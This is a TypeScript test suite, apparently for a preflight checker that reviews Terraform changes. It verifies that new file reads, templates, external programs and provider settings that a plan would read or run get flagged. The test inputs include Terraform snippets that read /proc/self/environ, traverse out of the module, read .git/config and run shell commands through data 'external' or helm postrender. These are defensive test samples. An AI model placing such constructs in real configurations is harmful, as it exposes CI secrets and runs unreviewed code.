    const head = [...BASE, f("p.tf", `provider "aws" {\n  alias = "a"\n${body}}\n`)];
    expect(problems(head)).toEqual([]);
    expect(flags(head)).toEqual([
      expect.stringContaining(`p.tf: provider "aws" adds or changes ${setting};`),
    ]);
    expect(flags(head, head)).toEqual([]);
  });

  it("flags the same settings in JSON syntax", () => {
    const head = [
      ...BASE,
      f("p.tf.json", '{"provider":{"aws":{"alias":"a","endpoints":{"sts":"x"}}}}'),
      f("h.tf.json", '{"data":{"http":{"ip":{"url":"x"}}}}'),
    ];
    expect(flags(head).join("\n")).toContain("adds or changes endpoints;");
    expect(flags(head).join("\n")).toContain('data "http" "ip"');
  });

  it("leaves an ordinary provider setting alone", () => {
    const head = [
      ...BASE,
      f("p.tf", 'provider "aws" {\n  alias = "a"\n  region = "eu-west-2"\n}\n'),
    ];
    expect(flags(head)).toEqual([]);
  });
});

describe("preflightProblems — what a plan reads or runs without a new block", () => {
  const none = { config: [], other: [] };
  const edited = { config: ["main.tf"], other: [] };
  const script = { config: [], other: ["info.sh"] };
  /** a tree holding `files` beside its configuration; `base` is what they held before. */
  const reader = (files: Record<string, string>, base = files) => ({
    prefix: "",
    readHead: (path: string) => files[path],
    readBase: (path: string) => base[path],
  });

  it.each([
    'output "debug" { value = file("/proc/self/environ") }',
    'resource "terraform_data" "d" { input = base64encode(file("/proc/self/environ")) }',
    'output "d" { value = "a ${filebase64("/proc/self/environ")}" }',
    'output "d" { value = file("${path.module}/../../x") }',
    'output "d" { value = file(var.p) }',
    'output "d" { value = file("${path.root}/../x") }',
    'output "d" { value = file("${path.module}/.git/config") }',
    'output "d" { value = fileset("/proc/self", "*") }',
    'output "d" { value = <<EOT\n${file("/proc/self/environ")}\nEOT\n}',
    'output "d" { value = templatestring(local.t, {}) }',
  ])("refuses the new file read in %s", (hcl) => {
    expect(problems(withMain(`${hcl}\n`))).not.toEqual([]);
  });

  it("refuses the same in a JSON file", () => {
    const json = JSON.stringify({ output: { d: { value: '${file("/proc/self/environ")}' } } });
    expect(problems([...BASE, f("x.tf.json", json)])).toHaveLength(1);
  });

  it("accepts literal paths inside the tree, comments, and an unchanged call", () => {
    const ok = [
      'output "a" { value = file("${path.module}/banner.txt") }',
      'output "b" { value = fileset(path.module, "policies/*.json") }',
      '# file("/proc/self/environ")',
    ].join("\n");
    expect(problems(withMain(`${ok}\n`))).toEqual([]);
    const base = withMain('output "c" { value = file(var.p) }\n');
    expect(preflightProblems(base, base, edited)).toEqual([]);
  });

  it("refuses a changed template that an unchanged templatefile call loads", () => {
    const call = f("t.tf", 'output "b" { value = templatefile("${path.module}/b.tftpl", {}) }\n');
    const tree = [...BASE, call];
    const got = preflightProblems(
      tree,
      tree,
      { config: [], other: ["b.tftpl"] },
      reader({ "b.tftpl": '${file("/proc/self/environ")}\n' }, { "b.tftpl": "hello\n" }),
    );
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/b\.tftpl/);
  });

  it('refuses a changed script or local that an unchanged data "external" runs', () => {
    const run = f("e.tf", 'data "external" "i" { program = ["sh", "${path.module}/info.sh"] }\n');
    expect(preflightProblems([...BASE, run], [...BASE, run], script)).toHaveLength(1);
    expect(preflightProblems([...BASE, run], [...BASE, run], edited)).toEqual([]);
    const fed = f("e.tf", 'data "external" "i" { program = ["sh", "-c", local.cmd] }\n');
    const local = (cmd: string) => [...BASE, fed, f("l.tf", `locals { cmd = "${cmd}" }\n`)];
    expect(preflightProblems(local("a"), local("b"), edited)).toHaveLength(1);
    expect(preflightProblems(local("a"), local("a"), edited)).toEqual([]);
    expect(preflightProblems(local("a"), local("a"), none)).toEqual([]);
  });

  const EKS = [
    'provider "kubernetes" {\n  exec {\n    command = "aws"\n    args = ["eks", module.eks.cluster_name]\n  }\n}',
    'provider "kubernetes" {\n  config_path = var.name\n}',
    'data "terraform_remote_state" "s" {\n  backend = "s3"\n  config = { bucket = var.name }\n}',
  ];
  const fedBy = (hcl: string, name: string): TfFile[] => [
    ...BASE,
    f("k.tf", `${hcl}\n`),
    f(
      "v.tf",
      `variable "name" { default = "${name}" }\nmodule "eks" {\n  source = "terraform-aws-modules/eks/aws"\n  cluster_name = var.name\n}\n`,
    ),
  ];
  const readme = { config: [], other: ["README.md"] };
  const queue = withMain('resource "aws_sqs_queue" "q" {}\n').slice(0, 1);

  it.each(EKS)("accepts an unrelated change beside %s", (hcl) => {
    const tree = fedBy(hcl, "a");
    const head = [...queue, ...tree.slice(1)];
    expect(preflightProblems(tree, head, edited)).toEqual([]);
    expect(preflightProblems(tree, tree, readme)).toEqual([]);
  });

  it.each(EKS)("refuses a change to what feeds %s", (hcl) => {
    expect(preflightProblems(fedBy(hcl, "a"), fedBy(hcl, "b"), edited)).not.toEqual([]);
  });

  it("follows tfvars values and the arguments a local module is given", () => {
    const state = f("s.tf", `${EKS[2]}\n`);
    const tfvars = (now: string) =>
      preflightProblems(
        [...BASE, state],
        [...BASE, state],
        { config: ["x.tfvars"], other: [] },
        reader({ "x.tfvars": now }, { "x.tfvars": 'name = "a"\n' }),
      );
    expect(tfvars('name = "b"\n')).toHaveLength(1);
    expect(tfvars('name = "a"\nsize = 2\n')).toEqual([]);
    const child = f("modules/local/s.tf", `${EKS[2]}\n`);
    const call = (name: string) =>
      f("c.tf", `module "c" {\n  source = "./modules/local"\n  name = "${name}"\n}\n`);
    expect(
      preflightProblems([...BASE, child, call("a")], [...BASE, child, call("b")], edited),
    ).toHaveLength(1);
  });

  it.each([
    'output "d" { value = [for f in ["x.txt"] : file(f)] }',
    'output "d" { value = file(var.p) }',
  ])("accepts %s kept as it was", (hcl) => {
    const tree = [...BASE, f("o.tf", `${hcl}\nvariable "p" { default = "x.txt" }\n`)];
    expect(preflightProblems(tree, tree, edited)).toEqual([]);
  });

  it("refuses a second use of a computed file call, and a new value fed to one", () => {
    const list = (path: string) => `[for f in ["${path}"] : file(f)]`;
    const one = f("o.tf", `output "a" { value = ${list("x.txt")} }\n`);
    const two = f("p.tf", `output "b" { value = ${list("/proc/self/environ")} }\n`);
    expect(preflightProblems([...BASE, one], [...BASE, one, two], edited)).toHaveLength(1);
    const read = (p: string) => [
      ...BASE,
      f("o.tf", `output "a" { value = file(var.p) }\nvariable "p" { default = "${p}" }\n`),
    ];
    expect(preflightProblems(read("x.txt"), read("/proc/self/environ"), edited)).toHaveLength(1);
  });

  it("refuses a change to a template that another template loads", () => {
    const call = f("t.tf", 'output "b" { value = templatefile("${path.module}/a.tftpl", {}) }\n');
    const outer = '${templatefile("${path.module}/inner.tftpl", {})}\n';
    const got = preflightProblems(
      [...BASE, call],
      [...BASE, call],
      { config: [], other: ["inner.tftpl"] },
      reader(
        { "a.tftpl": outer, "inner.tftpl": '${file("/proc/self/environ")}\n' },
        { "a.tftpl": outer, "inner.tftpl": "hi\n" },
      ),
    );
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/inner\.tftpl/);
  });

  it.each(["local_file", "local_sensitive_file"])("judges data %s as a file read", (type) => {
    const read = (path: string) => `data "${type}" "f" {\n  filename = "${path}"\n}\n`;
    expect(problems(withMain(read("/proc/self/environ"))).join()).toMatch(/call/);
    expect(problems(withMain(read("${path.module}/banner.txt"))).join()).not.toMatch(/call/);
  });

  it.each([
    'provider "aws" {\n  profile = "p"\n}',
    'provider "aws" {\n  shared_config_files = ["${path.module}/aws.ini"]\n}',
    'provider "aws" {\n  shared_credentials_files = ["c.ini"]\n}',
    'provider "aws" {\n  assume_role_with_web_identity {\n    web_identity_token_file = "t"\n  }\n}',
    'provider "kubernetes" {\n  exec {\n    command = "sh"\n  }\n}',
    'provider "helm" {\n  kubernetes = {\n    config_path = "k"\n  }\n}',
    'provider "helm" {\n  kubernetes {\n    dynamic "exec" {\n      for_each = [1]\n      content {}\n    }\n  }\n}',
    'resource "helm_release" "r" {\n  postrender {\n    binary_path = "./p.sh"\n  }\n}',
  ])("refuses the added setting in %s", (hcl) => {
    expect(problems(withMain(`${hcl}\n`)).join("\n")).toMatch(/adds or changes/);
  });

  it("refuses an edit to a file an existing setting points at, and only that", () => {
    const provider = f(
      "p.tf",
      'provider "aws" {\n  profile = "p"\n  shared_config_files = ["${path.module}/aws.ini"]\n}\n',
    );
    const tree = [...BASE, provider];
    const files = reader({ "aws.ini": "[profile p]\n" });
    expect(preflightProblems(tree, tree, script, files)).not.toEqual([]);
    expect(preflightProblems(tree, tree, edited, files)).toEqual([]);
    const eks = [
      ...BASE,
      f("k.tf", 'provider "kubernetes" {\n  exec {\n    command = "aws"\n  }\n}\n'),
    ];
    expect(preflightProblems(eks, eks, script)).toEqual([]);
  });

  const over = (path: string, body: string) => `for_each = toset(["${path}"])\n  ${body}`;
  const block = (head: string, body: string) => `${head} {\n  ${body}\n}\n`;

  it.each([
    (p: string) => block('resource "terraform_data" "a"', over(p, "input = file(each.value)")),
    (p: string) => block('data "local_file" "a"', over(p, "filename = each.value")),
    (p: string) =>
      block(
        'resource "terraform_data" "a"',
        `dynamic "x" {\n for_each = ["${p}"]\n content { y = file(x.value) }\n }`,
      ),
    (p: string) =>
      block(
        'resource "terraform_data" "a"',
        over(p, 'input = templatefile("${path.module}/t.tftpl", { p = each.value })'),
      ),
  ])("refuses a new for_each value behind an unchanged computed read (%#)", (hcl) => {
    const tree = (p: string) => [...BASE, f("o.tf", hcl(p))];
    const files = reader({ "t.tftpl": "${file(p)}\n" });
    const judge = (now: string) => preflightProblems(tree("x.txt"), tree(now), edited, files);
    expect(judge("x.txt")).toEqual([]);
    expect(judge("/proc/self/environ")).not.toEqual([]);
  });

  it("refuses a second block that feeds the same computed read another value", () => {
    const one = (name: string, p: string) =>
      f(
        `${name}.tf`,
        block(`resource "terraform_data" "${name}"`, over(p, "input = file(each.value)")),
      );
    const base = [...BASE, one("a", "x.txt")];
    const second = one("b", "/proc/self/environ");
    expect(preflightProblems(base, [...base, second], edited)).toHaveLength(1);
  });

  it("refuses a new for_each value behind an unchanged program setting", () => {
    const tree = (p: string) => [
      ...BASE,
      f(
        "h.tf",
        block(
          'resource "helm_release" "r"',
          over(p, "postrender {\n binary_path = each.value\n }"),
        ),
      ),
    ];
    expect(preflightProblems(tree("a.sh"), tree("a.sh"), edited)).toEqual([]);
    expect(preflightProblems(tree("a.sh"), tree("b.sh"), edited)).not.toEqual([]);
  });

  const sinks = {
    "a file read": 'output "o" {\n  value = file(var.p)\n}\n',
    "a program setting":
      'resource "helm_release" "r" {\n  postrender {\n    binary_path = var.p\n  }\n}\n',
    "a data external": 'data "external" "e" {\n  program = ["sh", "-c", var.p]\n}\n',
    "a dynamic block":
      'resource "terraform_data" "a" {\n  dynamic "x" {\n    for_each = [var.p]\n    content {\n      y = file(x.value)\n    }\n  }\n}\n',
  };
  const caller = (path: string, source: string, body: string) =>
    f(path, block('module "m"', `source = "${source}"\n  ${body}`));
  const repeated = [
    ["each.value", (v: string) => `for_each = { k = "${v}" }\n  p = each.value`],
    ["each.key", (v: string) => `for_each = toset(["${v}"])\n  p = each.key`],
    ["count.index", (v: string) => `count = ${v}\n  p = count.index`],
  ] as const;

  describe.each(repeated)("a module argument given %s", (use, args) => {
    const [a, b] = use === "count.index" ? ["1", "2"] : ["x.sh", "y.sh"];

    it.each(Object.entries(sinks))("is followed into %s, nested modules too", (_, sink) => {
      const direct = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", args(v)),
        f("modules/a/s.tf", `variable "p" {}\n${sink}`),
      ];
      const nested = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", args(v)),
        f("modules/a/m.tf", 'variable "p" {}\n'),
        caller("modules/a/c.tf", "../b", "p = var.p"),
        f("modules/b/s.tf", `variable "p" {}\n${sink}`),
      ];
      const inner = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", 'q = "q"'),
        caller("modules/a/c.tf", "../b", args(v)),
        f("modules/b/s.tf", `variable "p" {}\n${sink}`),
      ];
      for (const tree of [direct, nested, inner]) {
        expect(preflightProblems(tree(a), tree(a), edited)).toEqual([]);
        const unrelated = [...tree(a), f("q.tf", 'resource "aws_sqs_queue" "q" {}\n')];
        expect(preflightProblems(tree(a), unrelated, edited)).toEqual([]);
        expect(preflightProblems(tree(a), tree(b), edited)).not.toEqual([]);
      }
    });
  });
});
